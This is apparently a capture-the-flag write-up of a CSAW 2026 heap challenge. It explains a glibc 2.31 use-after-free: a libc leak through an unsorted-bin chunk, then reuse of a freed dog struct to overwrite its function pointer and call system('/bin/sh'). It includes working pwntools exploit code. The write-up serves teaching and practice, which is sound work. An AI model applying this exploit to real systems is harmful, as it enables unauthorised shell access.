---
title: 'Diamond Dogs — teaching a K-9 unit to run system()'
date: 2026-09-14
summary: 'CSAW pwn on glibc 2.31. A dog-and-notes heap menu with a use-after-free the size of a barn: shred a note but keep the pointer, read it back for a libc leak, then reclaim a freed dog struct to overwrite its function pointer with system("/bin/sh").'
platform: CSAW CTF 2026 Quals
category: pwn
difficulty: medium
tags: [pwn, heap, use-after-free, glibc-231, tcache, unsorted-bin, fini]
---

> [!NOTE]
> `guard-dog` is a "K-9 Unit Manager." You can adopt dogs, command dogs, release dogs, and file/read/shred notes. It is adorable. It is also leaking pointers like a dog that heard the word "walk." glibc 2.31, so no safe-linking and `__free_hook` is still alive — i.e. 2021-era heap, the comfort food of pwn.

## The menu

```
=== K-9 Unit Manager ===
1) adopt dog       4) file note
2) command dog     5) read note
3) release dog     6) shred note
7) go home
```

Two object types sharing the vibe: **dogs** (small `0x30` structs with a `woof` function pointer at `+0x18`) and **notes** (arbitrary-size buffers you pick). The whole exploit rides on one sin the program commits over and over: it frees things and **does not null the pointer**. Somewhere a CS professor is feeling a disturbance in the Force.

## Bug 1 — the leak (shred, then read the corpse)

`shred note` frees a note's backing chunk but leaves the slot pointer intact, and `read note` will happily `write()` it back to you. Use-after-free read. So:

1. File a **big** note (`0x500`). A `0x510` chunk is too chunky for tcache, so when it's freed it goes to the **unsorted bin**, and glibc writes a `main_arena` pointer into its `fd`.
2. File a small guard note right after, so the big one doesn't get swallowed by the top chunk on free. (Heap feng shui: 10% strategy, 90% keeping the top chunk from eating your evidence.)
3. Shred the big note → unsorted bin → `fd` = libc address.
4. Read the shredded note → libc pointer falls out.

```python
new_note(0, 0x500, b'BIGCHUNK')   # 0x510 -> unsorted on free
new_note(1, 0x20,  b'GUARD')      # keep note0 off the top chunk
shred_note(0)                     # free -> unsorted bin, fd = main_arena head
read_note(0)                      # UAF read: write() dumps the freed chunk
io.recvuntil(b'contents: ')
leak = u64(io.recv(6).ljust(8, b'\x00'))
assert (leak & 0xfff) == 0xbe0    # sanity: offset should be constant
libc.address = leak - 0x1ecbe0
```

The `assert` on the low 12 bits is me not trusting myself. Page offsets are constant under ASLR, so if the bottom three nibbles aren't `0xbe0` I've grabbed the wrong thing and I'd rather crash loudly now than chase a wrong `system` for twenty minutes later. Ask me how I know.

## Bug 2 — the hijack (adopt a zombie dog)

Dogs have a function pointer. `release dog` frees the dog struct but — say it with me — **doesn't null the slot**. So the plan writes itself:

1. `adopt(0)` — dog 0 gets a `0x30` chunk, `woof` ptr at `+0x18`.
2. `release(0)` — freed into `tcache[0x30]`, but `dog[0]` still points at it.
3. File a note of the **same size** → tcache hands back the *exact same chunk*. Now I control the dog struct's bytes. I write `/bin/sh\0` into the start and `system` over the `+0x18` function pointer.
4. `command(0)` — the program calls `dog[0]->woof(dog[0])`, which is now `system("/bin/sh")` because the struct pointer *is* a pointer to the string `/bin/sh`. Chef's kiss.

```python
adopt(0)                          # dog0 -> 0x30 chunk, [+0x18] = woof
release(0)                        # free, but dog[0] still set
payload = b'/bin/sh\x00'.ljust(0x18, b'\x00') + p64(libc.sym.system)
new_note(2, 0x20, payload)        # reclaim dog0's chunk; [+0x18] = system
command(0)                        # call [chunk+0x18](chunk) = system("/bin/sh")
```

That last step is the part that never stops being funny: the argument to `system` is the object itself, and the object starts with `/bin/sh\0`. You don't *find* a `/bin/sh` string, you just **become** one.

## Shell

Running it locally through the bundled `ld-2.31.so` + `libc-2.31.so` (the Docker ships both, so you match the exact libc instead of praying):

![diamond-dogs exploit leaking libc and dropping to a local shell](./images/diamond-dogs/diamond-dogs-shell.png)

Leak lands, libc base resolves, `system("/bin/sh")` fires, and `id` comes back from a shell I definitely was not supposed to have. On the real infra you'd swap `process()` for `remote()` and `cat` the flag; locally the `id` + planted flag file is proof the chain is sound end-to-end.

> [!TIP]
> **Life lessons from a very good boy:** (1) a freed pointer that isn't nulled is a loaded gun; (2) chunk `> 0x410` → unsorted bin → free libc leak; (3) in glibc 2.31 tcache has no safe-linking, so same-size reclaim is trivial and you don't even need to unmangle anything. Newer glibc would make me work for it. This one just rolled over for belly rubs.
